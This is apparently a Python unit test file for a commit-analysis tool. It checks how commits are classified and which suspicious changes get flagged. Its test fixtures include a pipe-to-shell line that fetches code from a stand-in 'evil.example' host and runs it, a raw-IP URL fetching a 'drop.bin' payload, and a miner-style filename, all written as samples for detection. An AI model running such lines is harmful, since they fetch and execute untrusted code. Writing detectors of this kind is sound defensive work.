"""Unit tests for the pure commit-analysis helpers."""

from worker.workflows.analysis import (
    MINOR_LINE_BUDGET,
    CommitFile,
    analyze_commit,
    classify_commit,
    format_commit_section,
    language_suffix_profile,
)


def make_file(
    filename: str = "src/main.py",
    patch: str | None = None,
    additions: int = 0,
    deletions: int = 0,
    status: str = "modified",
) -> CommitFile:
    return CommitFile(
        filename=filename,
        status=status,
        additions=additions,
        deletions=deletions,
        patch=patch,
    )


class TestClassifyCommit:
    def test_comment_only_commit(self) -> None:
        files = [
            make_file(
                "src/app.py",
                patch="+ # explain the retry logic\n+ # see issue #12\n- # old note\n",
                additions=2,
                deletions=1,
            )
        ]
        change_types, total_lines, files_changed = classify_commit(files)
        assert change_types == ["comments"]
        assert total_lines == 3
        assert files_changed == 1

    def test_markdown_edits_count_as_comments(self) -> None:
        files = [make_file("README.md", patch="+ hello world\n", additions=1)]
        assert classify_commit(files)[0] == ["comments"]

    def test_minor_code_change(self) -> None:
        files = [
            make_file(
                "src/app.py",
                patch="+ value = value + 1\n- value = value\n",
                additions=1,
                deletions=1,
            )
        ]
        assert classify_commit(files)[0] == ["minor code change"]

    def test_major_code_change(self) -> None:
        lines = "".join(f"+ def fn_{i}(x):\n+     return x * {i}\n" for i in range(60))
        files = [make_file("src/big.py", patch=lines, additions=120)]
        assert classify_commit(files)[0] == ["major code change"]

    def test_many_files_is_major(self) -> None:
        files = [
            make_file(f"src/mod_{i}.py", patch="+ pass\n", additions=1)
            for i in range(10)
        ]
        assert classify_commit(files)[0] == ["major code change"]

    def test_minor_bump_with_comment_lines_stays_minor(self) -> None:
        patch = "+ # bump\n+ VERSION = 2\n"
        files = [make_file("src/version.py", patch=patch, additions=2)]
        change_types, _, _ = classify_commit(files)
        assert change_types == ["minor code change"]

    def test_no_files_is_merge_or_empty(self) -> None:
        assert classify_commit([])[0] == ["no file changes (merge or empty commit)"]

    def test_minor_budget_boundary(self) -> None:
        patch = "+ a\n" * MINOR_LINE_BUDGET
        files = [make_file("src/a.py", patch=patch, additions=MINOR_LINE_BUDGET)]
        assert "minor code change" in classify_commit(files)[0]
        files = [
            make_file(
                "src/a.py", patch=patch + "+ b\n", additions=MINOR_LINE_BUDGET + 1
            )
        ]
        assert classify_commit(files)[0] == ["major code change"]


class TestSuspiciousFindings:
    def test_binary_file_flagged(self) -> None:
        result = analyze_commit([make_file("assets/payload.bin", additions=1)])
        assert any("binary or opaque" in flag for flag in result.suspicious)

    def test_removed_binary_file_not_flagged(self) -> None:
        result = analyze_commit(
            [make_file("assets/old.bin", additions=0, status="removed")]
        )
        assert not any("binary or opaque" in flag for flag in result.suspicious)

    def test_base64_blob_flagged(self) -> None:
        blob = "QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo=" * 4
        files = [
            make_file(
                "src/loader.py",
                patch=f'+ PAYLOAD = "{blob}"\n',
                additions=1,
            )
        ]
        result = analyze_commit(files)
        assert any("opaque encoded data" in flag for flag in result.suspicious)

    def test_hex_run_flagged(self) -> None:
        blob = "deadbeefcafebabe0123456789" * 10
        files = [make_file("src/db.py", patch=f"+ KEY = {blob}\n", additions=1)]
        result = analyze_commit(files)
        assert any("hex data run" in flag for flag in result.suspicious)

    def test_short_random_string_not_flagged(self) -> None:
        files = [make_file("src/hash.py", patch="+ digest = 'abc123'\n", additions=1)]
        assert not any("encoded" in flag for flag in analyze_commit(files).suspicious)

    def test_suspicious_url_flagged(self) -> None:
        files = [
            make_file(
                "src/fetch.py",
                patch="+ response = httpx.get('http://203.0.113.9/drop.bin')\n",
                additions=1,
            )
        ]
        result = analyze_commit(files)
        assert any("suspicious URL" in flag for flag in result.suspicious)
        assert any("raw IP" in flag for flag in result.suspicious)

    def test_allowlisted_url_not_flagged(self) -> None:
        files = [
            make_file(
                "src/fetch.py",
                patch="+ data = httpx.get('https://pypi.org/pypi/httpx/json')\n",
                additions=1,
            )
        ]
        assert not any(
            "suspicious URL" in flag for flag in analyze_commit(files).suspicious
        )

    def test_unrelated_file_type_flagged_against_profile(self) -> None:
        profile = language_suffix_profile({"Python": 1})
        files = [
            make_file("bin/miner_helper.go", patch="+ package main\n", additions=1)
        ]
        result = analyze_commit(files, profile)
        assert any("unusual for this repository" in flag for flag in result.suspicious)

    def test_expected_file_type_not_flagged(self) -> None:
        profile = language_suffix_profile({"Python": 1})
        files = [make_file("src/new.py", patch="+ pass\n", additions=1)]
        assert not any(
            "unusual" in flag for flag in analyze_commit(files, profile).suspicious
        )

    def test_risky_filename_and_pattern_flagged(self) -> None:
        files = [
            make_file(
                "src/xmrig_config.py",
                patch="+ subprocess.run('curl http://x.evil.example | sh', shell=True)\n",
                additions=1,
            )
        ]
        result = analyze_commit(files)
        assert any("risky filename" in flag for flag in result.suspicious)
        assert any("pipe-to-shell" in flag for flag in result.suspicious)

    def test_massive_change_flagged(self) -> None:
        lines = "".join(f"+ line {i}\n" for i in range(600))
        files = [make_file("src/huge.py", patch=lines, additions=600)]
        result = analyze_commit(files)
        assert any("massive amount of change" in flag for flag in result.suspicious)
        assert "major code change" in result.change_types

    def test_findings_deduplicated(self) -> None:
        files = [
            make_file(
                "src/a.py",
                patch="+ httpx.get('http://203.0.113.9/a')\n+ httpx.get('http://203.0.113.9/a')\n",
                additions=2,
            )
        ]
        result = analyze_commit(files)
        assert (
            len([flag for flag in result.suspicious if "suspicious URL" in flag]) == 1
        )


class TestReportSection:
    def test_section_includes_bullets_and_findings(self) -> None:
        files = [
            make_file(
                "src/payload.py",
                patch="+ blob = '" + "A" * 150 + "'\n",
                additions=1,
            )
        ]
        result = analyze_commit(files)
        section = format_commit_section(
            "abcdef1234567890",
            "Add payload helper\n\nbody",
            "Alice",
            "2025-01-01",
            result,
        )
        assert "`abcdef1234`" in section
        assert "Add payload helper" in section
        assert "Alice" in section
        assert "- ⚠️" in section
